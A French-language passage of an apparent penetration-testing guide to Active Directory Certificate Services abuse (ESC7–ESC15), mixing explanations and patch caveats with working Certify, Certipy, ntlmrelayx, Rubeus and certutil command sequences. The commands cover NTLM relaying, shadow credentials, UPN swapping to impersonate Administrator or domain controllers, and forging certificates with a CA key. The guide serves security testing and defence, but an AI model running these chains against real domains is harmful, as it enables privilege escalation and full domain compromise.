* Satisfaire aux exigences des stratégies d’application ou d’émission d’autres modèles vulnérables (entraînant une élévation de privilèges).
* Injecter des EKU ou des stratégies supplémentaires qui confèrent au certificat une confiance inattendue dans des systèmes tiers.

En bref, *Manage Certificates* – auparavant considéré comme la partie « moins puissante » d’ESC7 – peut désormais servir à obtenir une élévation complète de privilèges ou à assurer une persistance à long terme, sans modifier la configuration de l’AC ni nécessiter le droit plus restrictif *Manage CA* .

#### <span class="translation-source-anchor" id="abusing-the-primitive-with-certify-20"></span>Abuser de cette primitive avec Certify 2.0

1. **Soumettez une demande de certificat qui restera *en attente*.** Pour cela, vous pouvez utiliser un modèle qui exige l’approbation d’un gestionnaire :
   ```powershell
   Certify.exe request --ca SERVER\\CA-NAME --template SecureUser --subject "CN=User" --manager-approval
   # Take note of the returned Request ID
   ```

2. **Ajoutez une extension personnalisée à la demande en attente** à l’aide de la nouvelle commande `manage-ca` :
   ```powershell
   Certify.exe manage-ca --ca SERVER\\CA-NAME \
                     --request-id 1337 \
                     --set-extension "1.1.1.1=DER,10,01 01 00 00"  # fake issuance-policy OID
   ```
   Si le modèle ne définit pas déjà l’extension des stratégies d’émission de certificats, la valeur indiquée ci-dessus est conservée après l’émission.

3. **Émettez la demande** (si votre rôle vous confère également les droits d’approbation *Manage Certificates* ) ou attendez qu’un opérateur l’approuve. Une fois le certificat émis, téléchargez-le :
   ```powershell
   Certify.exe request-download --ca SERVER\\CA-NAME --id 1337
   ```

4. Le certificat obtenu contient désormais l’OID de stratégie d’émission malveillant et peut être utilisé dans des attaques ultérieures (par exemple, ESC13, l’élévation de privilèges dans le domaine, etc.).

> REMARQUE : La même attaque peut être exécutée avec Certipy ≥ 4.7 à l’aide de la commande `ca` et du paramètre `-set-extension`.

## <span class="translation-source-anchor" id="ntlm-relay-to-ad-cs-http-endpoints--esc8"></span>Relais NTLM vers les points de terminaison HTTP d’AD CS – ESC8

### <span class="translation-source-anchor" id="explanation-9"></span>Explication

> [!TIP]
> Dans les environnements où **AD CS est installé**, s’il existe un **point de terminaison d’inscription Web vulnérable** et qu’au moins un **modèle de certificat est publié** et autorise **l’inscription des ordinateurs du domaine et l’authentification du client** (comme le modèle par défaut **`Machine`** ), il devient possible pour **un attaquant de compromettre n’importe quel ordinateur dont le service Spouleur est actif**!

AD CS prend en charge plusieurs **méthodes d’inscription basées sur HTTP** , disponibles par l’intermédiaire de rôles de serveur supplémentaires que les administrateurs peuvent installer. Ces interfaces d’inscription de certificats basées sur HTTP sont vulnérables aux **attaques par relais NTLM**. Depuis une **machine compromise, un attaquant peut usurper l’identité de n’importe quel compte AD qui s’authentifie via NTLM entrant**. En usurpant l’identité du compte de la victime, un attaquant peut accéder à ces interfaces web pour **demander un certificat d’authentification client à l’aide des modèles de certificat `User` ou `Machine`**.

- L’**interface d’inscription web** (une ancienne application ASP disponible à l’adresse `http://<caserver>/certsrv/`), utilise HTTP uniquement par défaut, ce qui ne protège pas contre les attaques par relais NTLM. En outre, elle n’autorise explicitement que l’authentification NTLM via son en-tête HTTP Authorization, ce qui rend inapplicables des méthodes d’authentification plus sécurisées comme Kerberos.
- Le **Certificate Enrollment Service** (CES), le service web **Certificate Enrollment Policy** (CEP) et le **Network Device Enrollment Service** (NDES) prennent en charge par défaut l’authentification Negotiate via leur en-tête HTTP Authorization. L’authentification Negotiate **prend en charge à la fois** Kerberos et **NTLM**, ce qui permet à un attaquant de **rétrograder vers l’authentification NTLM** lors d’attaques par relais. Bien que ces services web activent HTTPS par défaut, HTTPS à lui seul **ne protège pas contre les attaques par relais NTLM**. La protection contre les attaques par relais NTLM des services HTTPS n’est possible que si HTTPS est associé à la liaison de canal. Malheureusement, AD CS n’active pas la protection étendue pour l’authentification (EPA) dans IIS, pourtant nécessaire à la liaison de canal.<sup>[[6]](#references)</sup>

Un **problème** courant des attaques par relais NTLM tient à la **courte durée des sessions NTLM** et à l’impossibilité pour l’attaquant d’interagir avec les services qui **exigent la signature NTLM**.

Cette limitation peut toutefois être contournée en exploitant une attaque par relais NTLM pour obtenir un certificat pour l’utilisateur : la période de validité du certificat détermine la durée de la session, et le certificat peut être utilisé avec des services qui **exigent la signature NTLM**. Pour savoir comment utiliser un certificat volé, consultez :


{{#ref}}
account-persistence.md
{{#endref}}

Une autre limite des attaques par relais NTLM est qu’**un compte victime doit s’authentifier auprès d’une machine contrôlée par l’attaquant**. L’attaquant peut attendre ou tenter de **forcer** cette authentification :


{{#ref}}
../printers-spooler-service-abuse.md
{{#endref}}

### <span class="translation-source-anchor" id="abuse-6"></span>**Exploitation**

[**Certify**](https://github.com/GhostPack/Certify) : `cas` énumère les **points de terminaison HTTP AD CS activés** :<sup>[[4]](#references)</sup>

```
Certify.exe cas
```

<figure><img src="../../../images/image (72).png" alt=""><figcaption></figcaption></figure>

La propriété `msPKI-Enrollment-Servers` est utilisée par les autorités de certification (CA) d’entreprise pour stocker les points de terminaison du Certificate Enrollment Service (CES). Ces points de terminaison peuvent être analysés et répertoriés à l’aide de l’outil **Certutil.exe** :

```
certutil.exe -enrollmentServerURL -config DC01.DOMAIN.LOCAL\DOMAIN-CA
```

<figure><img src="../../../images/image (757).png" alt=""><figcaption></figcaption></figure>

```bash
Import-Module PSPKI
Get-CertificationAuthority | select Name,Enroll* | Format-List *
```

<figure><img src="../../../images/image (940).png" alt=""><figcaption></figcaption></figure>

#### <span class="translation-source-anchor" id="abuse-with-certify"></span>Exploitation avec Certify

```bash
## In the victim machine
# Prepare to send traffic to the compromised machine 445 port to 445 in the attackers machine
PortBender redirect 445 8445
rportfwd 8445 127.0.0.1 445
# Prepare a proxy that the attacker can use
socks 1080

## In the attackers
proxychains ntlmrelayx.py -t http://<AC Server IP>/certsrv/certfnsh.asp -smb2support --adcs --no-http-server

# Force authentication from victim to compromised machine with port forwards
execute-assembly C:\SpoolSample\SpoolSample\bin\Debug\SpoolSample.exe <victim> <compromised>
```

#### <span class="translation-source-anchor" id="abuse-with-certipy"></span>Exploitation avec [Certipy](https://github.com/ly4k/Certipy)

Par défaut, Certipy demande un certificat basé sur le modèle `Machine` ou `User`, selon que le nom du compte relayé se termine ou non par `$`. Pour spécifier un autre modèle, utilisez le paramètre `-template`.

Une technique comme [PetitPotam](https://github.com/ly4k/PetitPotam) peut ensuite être utilisée pour contraindre l’authentification. Pour les contrôleurs de domaine, il faut spécifier `-template DomainController`.

```bash
certipy relay -ca ca.corp.local
Certipy v4.0.0 - by Oliver Lyak (ly4k)

[*] Targeting http://ca.corp.local/certsrv/certfnsh.asp
[*] Listening on 0.0.0.0:445
[*] Requesting certificate for 'CORP\\Administrator' based on the template 'User'
[*] Got certificate with UPN 'Administrator@corp.local'
[*] Certificate object SID is 'S-1-5-21-980154951-4172460254-2779440654-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

## <span class="translation-source-anchor" id="no-security-extension---esc9"></span>Aucune extension de sécurité – ESC9 <a href="#id-5485" id="id-5485"></a>

### <span class="translation-source-anchor" id="explanation-10"></span>Explication

La valeur **`CT_FLAG_NO_SECURITY_EXTENSION`** (`0x80000`) de **`msPKI-Enrollment-Flag`**, désignée sous le nom ESC9, omet l’extension SID `szOID_NTDS_CA_SECURITY_EXT` d’un certificat. Les anciens exemples d’ESC9 dépendent du comportement de compatibilité du KDC (`StrongCertificateBindingEnforcement=1`) ou d’une voie distincte de mappage Schannel faible. La valeur `1` est un **paramètre de compatibilité historique**, et non une valeur par défaut actuelle : Microsoft indique que la surcharge du KDC n’est plus prise en charge depuis la mise à jour de sécurité Windows du 9 septembre 2025. Vérifiez les mises à jour réellement installées sur la cible et le point de terminaison d’authentification avant d’appliquer une ancienne procédure.<sup>[[7]](#references)</sup> Voir les [recommandations de déploiement de Microsoft](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers).

Les conditions dans lesquelles la configuration de cet indicateur devient importante sont les suivantes :

- Sur un KDC ancien compatible, la stratégie effective de liaison des certificats autorise le mappage ; sinon, le point de terminaison Schannel active séparément le mappage UPN au moyen du bit `0x4` de `CertificateMappingMethods`.
- Le certificat porte l’indicateur `CT_FLAG_NO_SECURITY_EXTENSION` dans le paramètre `msPKI-Enrollment-Flag`.
- Le certificat spécifie un EKU d’authentification client.
- Des autorisations `GenericWrite` sont disponibles sur un compte quelconque afin d’en compromettre un autre.

### <span class="translation-source-anchor" id="abuse-scenario"></span>Scénario d’exploitation

Supposons que `John@corp.local` dispose d’autorisations `GenericWrite` sur `Jane@corp.local` et cherche à compromettre `Administrator@corp.local`. Le modèle de certificat `ESC9`, auquel `Jane@corp.local` est autorisée à s’inscrire, est configuré avec l’indicateur `CT_FLAG_NO_SECURITY_EXTENSION` dans son paramètre `msPKI-Enrollment-Flag`.

Tout d’abord, le hachage de `Jane` est obtenu à l’aide de Shadow Credentials, grâce aux autorisations `GenericWrite` de `John` :

```bash
certipy shadow auto -username John@corp.local -password Passw0rd! -account Jane
```

Ensuite, le `userPrincipalName` de `Jane` est modifié en `Administrator`, en omettant volontairement la partie domaine `@corp.local` :

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Cette modification ne viole aucune contrainte, car `Administrator@corp.local` reste distinct du `userPrincipalName` de `Administrator`.

Le modèle de certificat `ESC9`, identifié comme vulnérable, est ensuite utilisé pour demander un certificat en tant que `Jane` :

```bash
certipy req -username jane@corp.local -hashes <hash> -ca corp-DC-CA -template ESC9
```

On constate que le `userPrincipalName` du certificat correspond à `Administrator`, sans aucun « SID d’objet ».

Le `userPrincipalName` de `Jane` est ensuite rétabli à sa valeur d’origine, `Jane@corp.local` :

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

Une tentative d’authentification avec le certificat délivré permet alors d’obtenir le hachage NT de `Administrator@corp.local`. La commande doit inclure `-domain <domain>` car le certificat ne spécifie aucun domaine :

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

## <span class="translation-source-anchor" id="weak-certificate-mappings---esc10"></span>Mappages de certificats faibles - ESC10

### <span class="translation-source-anchor" id="explanation-11"></span>Explication

Deux stratégies distinctes de mappage des certificats sont souvent évoquées dans le cadre d’ESC10. Consultez le paramètre du point de terminaison qui gère réellement l’authentification concernée :

- `CertificateMappingMethods` de Schannel, sous `HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\SecurityProviders\Schannel`, contrôle le mappage des certificats clients TLS sur le serveur d’applications. Le bit UPN est `0x4` ; sur les systèmes mis à jour, la valeur par défaut est `0x18` (`0x8 | 0x10`).
- KDC `StrongCertificateBindingEnforcement` sous `HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Services\Kdc` contrôlait historiquement la compatibilité de liaison des certificats Kerberos. La valeur `1` n’est pas une valeur par défaut actuelle fiable, et Microsoft a mis fin à la prise en charge de cette substitution avec la mise à jour de sécurité Windows du 9 septembre 2025. Son état ne décrit pas à lui seul le mappage UPN de Schannel.<sup>[[7]](#references)</sup>

**Cas 1**

Historiquement, lorsqu’un ancien KDC respectait `StrongCertificateBindingEnforcement=0` ; vérifiez le niveau de mise à jour, car cette substitution n’est plus prise en charge sur les systèmes actuels corrigés.

**Cas 2**

Lorsque le point de terminaison du certificat client Schannel a activé le bit UPN de `CertificateMappingMethods` (`0x4`). Il s’agit d’un paramètre distinct du renforcement de la liaison côté KDC ; il faut toujours un certificat d’authentification client pouvant être inscrit, ainsi qu’un contrôle effectif de l’attribut du compte utilisé pour le mappage.

### <span class="translation-source-anchor" id="abuse-case-1"></span>Cas d’abus 1

Dans un déploiement ancien où le KDC respecte encore `StrongCertificateBindingEnforcement=0`, le contrôle de l’attribut `userPrincipalName` d’un compte peut contribuer à une voie de mappage faible vers un autre compte. L’inscription du certificat, le mappage, l’identité cible et la réussite de l’authentification doivent être vérifiés séparément ; une ACE `GenericWrite` ou une valeur de registre ne suffit pas à établir une prise de contrôle.

Par exemple, s’il dispose des autorisations `GenericWrite` sur `Jane@corp.local`, un attaquant cherche à compromettre `Administrator@corp.local`. La procédure est similaire à ESC9 et permet d’utiliser n’importe quel modèle de certificat.

Tout d’abord, le hachage de `Jane` est récupéré à l’aide de Shadow Credentials, en exploitant `GenericWrite`.

```bash
certipy shadow autho -username John@corp.local -p Passw0rd! -a Jane
```

Ensuite, l’attribut `userPrincipalName` de `Jane` est modifié en `Administrator`, en omettant volontairement la partie `@corp.local` afin d’éviter une violation de contrainte.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Administrator
```

Ensuite, un certificat permettant l’authentification client est demandé en tant que `Jane`, à l’aide du modèle `User` par défaut.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

L’attribut `userPrincipalName` de `Jane` est ensuite rétabli à sa valeur initiale, `Jane@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn Jane@corp.local
```

L’authentification avec le certificat obtenu fournit le hachage NT de `Administrator@corp.local` ; il faut préciser le domaine dans la commande, car le certificat ne contient aucune information sur le domaine.

```bash
certipy auth -pfx administrator.pfx -domain corp.local
```

### <span class="translation-source-anchor" id="abuse-case-2"></span>Cas d’abus 2

Lorsque `CertificateMappingMethods` contient l’indicateur de bit `UPN` (`0x4`), un compte A doté des autorisations `GenericWrite` peut compromettre tout compte B dépourvu de la propriété `userPrincipalName`, y compris les comptes d’ordinateur et l’administrateur de domaine intégré `Administrator`.

Dans cet exemple, l’objectif est de compromettre `DC$@corp.local`, en commençant par récupérer le hachage de `Jane` au moyen de Shadow Credentials, grâce à `GenericWrite`.

```bash
certipy shadow auto -username John@corp.local -p Passw0rd! -account Jane
```

L’attribut `userPrincipalName` de `Jane` est ensuite défini sur `DC$@corp.local`.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'DC$@corp.local'
```

Un certificat d’authentification client est demandé en tant que `Jane`, à l’aide du modèle `User` par défaut.

```bash
certipy req -ca 'corp-DC-CA' -username Jane@corp.local -hashes <hash>
```

Une fois cette opération terminée, l’attribut `userPrincipalName` de `Jane` est rétabli à sa valeur initiale.

```bash
certipy account update -username John@corp.local -password Passw0rd! -user Jane -upn 'Jane@corp.local'
```

Pour s’authentifier via Schannel, l’option `-ldap-shell` de Certipy est utilisée, et l’authentification réussit en tant que `u:CORP\DC$`.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Dans le shell LDAP, des commandes telles que `set_rbcd` permettent de lancer des attaques par délégation contrainte basée sur les ressources (RBCD), susceptibles de compromettre le contrôleur de domaine.

```bash
certipy auth -pfx dc.pfx -dc-ip 172.16.126.128 -ldap-shell
```

Cette vulnérabilité concerne également tout compte utilisateur dépourvu de `userPrincipalName` ou pour lequel celui-ci ne correspond pas à `sAMAccountName`. Le compte par défaut `Administrator@corp.local` constitue une cible de choix en raison de ses privilèges LDAP élevés et de l’absence par défaut de `userPrincipalName`.

## <span class="translation-source-anchor" id="relaying-ntlm-to-icpr---esc11"></span>Relais de NTLM vers ICPR - ESC11

### <span class="translation-source-anchor" id="explanation-12"></span>Explication

Si le serveur de l’autorité de certification n’est pas configuré avec `IF_ENFORCEENCRYPTICERTREQUEST`, il est possible de lancer des attaques par relais NTLM sans signature via le service RPC. [Référence ici](https://blog.compass-security.com/2022/11/relaying-to-ad-certificate-services-over-rpc/).<sup>[[10]](#references)</sup>

Vous pouvez utiliser `certipy` pour vérifier si `Enforce Encryption for Requests` est désactivé ; certipy signalera alors les vulnérabilités `ESC11`.

```bash
$ certipy find -u <user>@domain.local -p 'password' -dc-ip 192.168.100.100 -stdout
Certipy v4.0.0 - by Oliver Lyak (ly4k)

Certificate Authorities
  0
    CA Name                             : DC01-CA
    DNS Name                            : DC01.domain.local
    Certificate Subject                 : CN=DC01-CA, DC=domain, DC=local
    ....
    Enforce Encryption for Requests     : Disabled
    ....
    [!] Vulnerabilities
      ESC11                             : Encryption is not enforced for ICPR requests and Request Disposition is set to Issue

```

### <span class="translation-source-anchor" id="abuse-scenario-1"></span>Scénario d’exploitation

Il faut configurer un serveur relais :

```bash
$ certipy relay -target 'rpc://DC01.domain.local' -ca 'DC01-CA' -dc-ip 192.168.100.100
Certipy v4.7.0 - by Oliver Lyak (ly4k)

[*] Targeting rpc://DC01.domain.local (ESC11)
[*] Listening on 0.0.0.0:445
[*] Connecting to ncacn_ip_tcp:DC01.domain.local[135] to determine ICPR stringbinding
[*] Attacking user 'Administrator@DOMAIN'
[*] Template was not defined. Defaulting to Machine/User
[*] Requesting certificate for user 'Administrator' with template 'User'
[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 10
[*] Got certificate with UPN 'Administrator@domain.local'
[*] Certificate object SID is 'S-1-5-21-1597581903-3066826612-568686062-500'
[*] Saved certificate and private key to 'administrator.pfx'
[*] Exiting...
```

Remarque : pour les contrôleurs de domaine, vous devez spécifier `-template` dans DomainController.

Ou utiliser [la version dérivée d’impacket de sploutchy](https://github.com/sploutchy/impacket) :

```bash
$ ntlmrelayx.py -t rpc://192.168.100.100 -rpc-mode ICPR -icpr-ca-name DC01-CA -smb2support
```

## <span class="translation-source-anchor" id="shell-access-to-adcs-ca-with-yubihsm---esc12"></span>Accès shell à l’autorité de certification ADCS avec YubiHSM - ESC12

### <span class="translation-source-anchor" id="explanation-13"></span>Explication

Les administrateurs peuvent configurer l’autorité de certification pour qu’elle stocke sa clé sur un périphérique externe, tel que le « Yubico YubiHSM2 ».

Si un périphérique USB est connecté au serveur de l’autorité de certification par un port USB, ou à un serveur de périphériques USB si le serveur de l’autorité de certification est une machine virtuelle, un code d’authentification (parfois appelé « mot de passe ») est nécessaire au fournisseur de stockage de clés pour générer et utiliser des clés dans le YubiHSM.

Ce code/cette clé est stocké(e) en texte clair dans le registre, sous `HKEY_LOCAL_MACHINE\SOFTWARE\Yubico\YubiHSM\AuthKeysetPassword`.

Référence [ici](https://pkiblog.knobloch.info/esc12-shell-access-to-adcs-ca-with-yubihsm).<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="abuse-scenario-2"></span>Scénario d’exploitation

Si la clé privée de l’autorité de certification est stockée sur un périphérique USB physique, il est possible de la récupérer lorsque vous obtenez un accès shell.

Tout d’abord, vous devez obtenir le certificat de l’autorité de certification (il est public), puis :

```cmd
# import it to the user store with CA certificate
$ certutil -addstore -user my <CA certificate file>

# Associated with the private key in the YubiHSM2 device
$ certutil -csp "YubiHSM Key Storage Provider" -repairstore -user my <CA Common Name>
```

Enfin, utilisez la commande certutil `-sign` pour forger un nouveau certificat arbitraire à l’aide du certificat de l’autorité de certification et de sa clé privée.

## <span class="translation-source-anchor" id="oid-group-link-abuse---esc13"></span>Abus de liaison de groupe OID - ESC13

### <span class="translation-source-anchor" id="explanation-14"></span>Explication

L’attribut `msPKI-Certificate-Policy` permet d’ajouter la stratégie d’émission au modèle de certificat. Les objets `msPKI-Enterprise-Oid` chargés des stratégies d’émission peuvent être localisés dans le contexte de nommage Configuration (CN=OID,CN=Public Key Services,CN=Services) du conteneur OID de l’infrastructure à clé publique. Une stratégie peut être liée à un groupe AD à l’aide de l’attribut `msDS-OIDToGroupLink` de cet objet, ce qui permet à un système d’autoriser un utilisateur présentant le certificat comme s’il était membre du groupe. [Référence ici](https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53).<sup>[[12]](#references)</sup>

Autrement dit, lorsqu’un utilisateur est autorisé à inscrire un certificat et que celui-ci est lié à un groupe OID, l’utilisateur peut hériter des privilèges de ce groupe.

Utilisez [Check-ADCSESC13.ps1](https://github.com/JonasBK/Powershell/blob/master/Check-ADCSESC13.ps1) pour rechercher OIDToGroupLink :

```bash
Enumerating OIDs
------------------------
OID 23541150.FCB720D24BC82FBD1A33CB406A14094D links to group: CN=VulnerableGroup,CN=Users,DC=domain,DC=local

OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
Enumerating certificate templates
------------------------
Certificate template VulnerableTemplate may be used to obtain membership of CN=VulnerableGroup,CN=Users,DC=domain,DC=local

Certificate template Name: VulnerableTemplate
OID DisplayName: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID DistinguishedName: CN=23541150.FCB720D24BC82FBD1A33CB406A14094D,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,DC=domain,DC=local
OID msPKI-Cert-Template-OID: 1.3.6.1.4.1.311.21.8.3025710.4393146.2181807.13924342.9568199.8.4253412.23541150
OID msDS-OIDToGroupLink: CN=VulnerableGroup,CN=Users,DC=domain,DC=local
------------------------
```

### <span class="translation-source-anchor" id="abuse-scenario-3"></span>Scénario d’abus

Pour trouver les autorisations d’un utilisateur, vous pouvez utiliser `certipy find` ou `Certify.exe find /showAllPermissions`.

Si `John` est autorisé à inscrire `VulnerableTemplate`, l’utilisateur peut hériter des privilèges du groupe `VulnerableGroup`.

Il lui suffit de spécifier le modèle pour obtenir un certificat doté des droits OIDToGroupLink.

```bash
certipy req -u "John@domain.local" -p "password" -dc-ip 192.168.100.100 -target "DC01.domain.local" -ca 'DC01-CA' -template 'VulnerableTemplate'
```

## <span class="translation-source-anchor" id="explicit-certificate-mapping-abuse--esc14"></span>Abus du mappage explicite des certificats — ESC14

### <span class="translation-source-anchor" id="explanation-15"></span>Explication

La description à https://github.com/ly4k/Certipy/wiki/06-%E2%80%90-Privilege-Escalation#esc14-weak-explicit-certificate-mapping est remarquablement complète. Vous trouverez ci-dessous une citation du texte original.<sup>[[14]](#references)</sup>

ESC14 concerne les vulnérabilités dues à un « mappage explicite faible des certificats », principalement causées par l’utilisation abusive ou la configuration non sécurisée de l’attribut `altSecurityIdentities` sur les comptes d’utilisateurs ou d’ordinateurs Active Directory. Cet attribut à valeurs multiples permet aux administrateurs d’associer manuellement des certificats X.509 à un compte AD à des fins d’authentification. Lorsqu’ils sont renseignés, ces mappages explicites peuvent remplacer la logique de mappage par défaut des certificats, qui s’appuie généralement sur les UPN ou les noms DNS du SAN du certificat, ou sur le SID intégré à l’extension de sécurité `szOID_NTDS_CA_SECURITY_EXT`.

Un mappage « faible » se produit lorsque la valeur de chaîne utilisée dans l’attribut `altSecurityIdentities` pour identifier un certificat est trop générale, facile à deviner, repose sur des champs de certificat non uniques ou utilise des éléments de certificat faciles à usurper. Si un attaquant peut obtenir ou créer un certificat dont les attributs correspondent à un tel mappage explicite faible pour un compte privilégié, il peut utiliser ce certificat pour s’authentifier en tant que ce compte et usurper son identité.

Voici des exemples de chaînes de mappage potentiellement faibles pour `altSecurityIdentities` :

- Mappage uniquement par un nom commun (CN) de sujet courant : par exemple, `X509:<S>CN=SomeUser`. Un attaquant pourrait obtenir un certificat portant ce CN auprès d’une source moins sécurisée.
- Utilisation de noms distinctifs (DN) d’émetteur ou de sujet trop génériques, sans précision supplémentaire telle qu’un numéro de série spécifique ou un identificateur de clé de sujet : par exemple, `X509:<I>CN=SomeInternalCA<S>CN=GenericUser`.
- Utilisation d’autres modèles prévisibles ou d’identifiants non cryptographiques qu’un attaquant pourrait satisfaire dans un certificat qu’il peut obtenir légitimement ou falsifier (s’il a compromis une autorité de certification ou trouvé un modèle vulnérable, comme dans ESC1).

L’attribut `altSecurityIdentities` prend en charge différents formats de mappage, notamment :

- `X509:<I>IssuerDN<S>SubjectDN` (mappage par DN complet de l’émetteur et du sujet)
- `X509:<SKI>SubjectKeyIdentifier` (mappage par la valeur de l’extension Subject Key Identifier du certificat)
- `X509:<SR>SerialNumberBackedByIssuerDN` (mappage par numéro de série, implicitement qualifié par le DN de l’émetteur) — il ne s’agit pas d’un format standard ; on utilise généralement `<I>IssuerDN<SR>SerialNumber`.
- `X509:<RFC822>EmailAddress` (mappage par un nom RFC822, généralement une adresse e-mail, provenant du SAN)
- `X509:<SHA1-PUKEY>Thumbprint-of-Raw-PublicKey` (mappage par un hachage SHA1 de la clé publique brute du certificat — généralement robuste)

La sécurité de ces mappages dépend des identifiants qu’ils contiennent. Microsoft classe comme **faibles** les mappages fondés sur des noms de messagerie ou de sujet, notamment `X509:<RFC822>`. En mode d’application complète, un certificat sans mappage fort est rejeté ; la mise à jour de sécurité Windows de septembre 2025 a supprimé la possibilité de revenir au mode de compatibilité. Un mappage faible à lui seul ne constitue donc pas une méthode d’usurpation d’identité fiable à l’heure actuelle. Vérifiez le niveau de mise à jour réel du contrôleur de domaine et son comportement en matière de mappage des certificats avant d’évaluer un scénario de mappage faible. Un accès en écriture à `altSecurityIdentities` constitue une piste distincte : un attaquant disposant d’un certificat de confiance approprié peut être en mesure d’ajouter un mappage explicite **fort** , sous réserve des autorisations effectives et de la validation du certificat. Consultez [Microsoft KB5014754](https://support.microsoft.com/en-us/servicing/os/windows-server/2022/05/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers) et [les travaux de recherche sur ESC14](https://specterops.io/blog/2024/02/28/adcs-esc14-abuse-technique/).

Les échecs d’authentification par certificat doivent également être diagnostiqués : un compte cible désactivé ou un mot de passe expiré peut empêcher la connexion même si le certificat lui-même reste valide.

### <span class="translation-source-anchor" id="abuse-scenario-4"></span>Scénario d’abus

ESC14 cible les **mappages explicites de certificats** dans Active Directory (AD), plus précisément l’attribut `altSecurityIdentities`. Si cet attribut est défini (par conception ou à la suite d’une erreur de configuration), les attaquants peuvent usurper l’identité de comptes en présentant des certificats correspondant au mappage.

#### <span class="translation-source-anchor" id="scenario-a-attacker-can-write-to-altsecurityidentities"></span>Scénario A : l’attaquant peut écrire dans `altSecurityIdentities`

 **Prérequis** : l’attaquant dispose d’autorisations d’écriture sur l’attribut `altSecurityIdentities` du compte cible, ou de l’autorisation de les accorder sous la forme de l’une des autorisations suivantes sur l’objet AD cible :  
- Propriété d’écriture `altSecurityIdentities`  
- Propriété d’écriture `Public-Information`  
- Propriété d’écriture (toutes)  
- `WriteDACL`  
- `WriteOwner`*  
- `GenericWrite`  
- `GenericAll`  
- Propriétaire*.
#### <span class="translation-source-anchor" id="scenario-b-target-has-weak-mapping-via-x509rfc822-email"></span>Scénario B : la cible possède un mappage faible via X509RFC822 (adresse e-mail)

- **Prérequis historique/conditionnel** : la cible possède un mappage X509RFC822 faible dans `altSecurityIdentities`, l’attaquant peut modifier l’attribut `mail` d’un inscrit, et un modèle approprié inclut cette adresse e-mail dans un certificat d’authentification client sans liaison SID contradictoire. L’authentification exige également un environnement qui accepte encore le mappage faible ; le mode d’application complète rejette les mappages de certificats uniquement faibles. Un attribut `mail` modifiable constitue à lui seul une simple piste.
#### <span class="translation-source-anchor" id="scenario-c-target-has-x509issuersubject-mapping"></span>Scénario C : la cible possède un mappage X509IssuerSubject

- **Prérequis** : la cible possède un mappage explicite X509IssuerSubject faible dans `altSecurityIdentities`. L’attaquant peut définir l’attribut `cn` ou `dNSHostName` d’un principal victime afin qu’il corresponde au sujet du mappage X509IssuerSubject de la cible. L’attaquant peut alors inscrire un certificat au nom de la victime et l’utiliser pour s’authentifier en tant que cible.
#### <span class="translation-source-anchor" id="scenario-d-target-has-x509subjectonly-mapping"></span>Scénario D : la cible possède un mappage X509SubjectOnly

- **Condition préalable** : la cible possède un mappage explicite X509SubjectOnly faible dans `altSecurityIdentities`. L’attaquant peut définir l’attribut `cn` ou `dNSHostName` d’un principal victime pour qu’il corresponde au sujet du mappage X509SubjectOnly de la cible. L’attaquant peut alors inscrire un certificat au nom de la victime et utiliser ce certificat pour s’authentifier en tant que cible.
### <span class="translation-source-anchor" id="concrete-operations"></span>opérations concrètes
#### <span class="translation-source-anchor" id="scenario-a"></span>Scénario A

Demander un certificat à partir du modèle de certificat `Machine`

```bash
.\Certify.exe request /ca:<ca> /template:Machine /machine
```

 Enregistrer et convertir le certificat

```bash
certutil -MergePFX .\esc13.pem .\esc13.pfx
```

 S’authentifier (à l’aide du certificat)

```bash
.\Rubeus.exe asktgt /user:<user> /certificate:C:\esc13.pfx /nowrap
```

Nettoyage (facultatif)

```bash
Remove-AltSecIDMapping -DistinguishedName "CN=TargetUserA,CN=Users,DC=external,DC=local" -MappingString "X509:<I>DC=local,DC=external,CN=external-EXTCA01-CA<SR>250000000000a5e838c6db04f959250000006c"
```

Pour des méthodes d’attaque plus précises dans différents scénarios d’attaque, consultez la ressource suivante : [adcs-esc14-abuse-technique](https://posts.specterops.io/adcs-esc14-abuse-technique-333a004dc2b9#aca0).<sup>[[13]](#references)</sup>

## <span class="translation-source-anchor" id="ekuwu-application-policiescve-2024-49019---esc15"></span>Stratégies d’application EKUwu (CVE-2024-49019) - ESC15

### <span class="translation-source-anchor" id="explanation-16"></span>Explication

La [recherche originale sur ESC15](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc) explique comment les stratégies d’application fournies lors d’une demande basée sur un modèle V1 peuvent remplacer l’utilisation de clé étendue configurée sur une **autorité de certification émettrice non corrigée**.<sup>[[15]](#references)</sup> Un modèle candidat doit également être publié et permettre l’inscription, autoriser les propriétés de sujet/requête requises et ne comporter aucune approbation bloquante ni exigence de signature. Les droits d’inscription ne suffisent pas à prouver qu’une exploitation est possible. L’utilisation de Certificate Request Agent peut également dépendre d’un second modèle adapté et de restrictions liées à l’agent d’inscription ; vérifiez l’état des correctifs de l’autorité de certification et le résultat de l’émission avant d’affirmer que cette voie est exploitable.

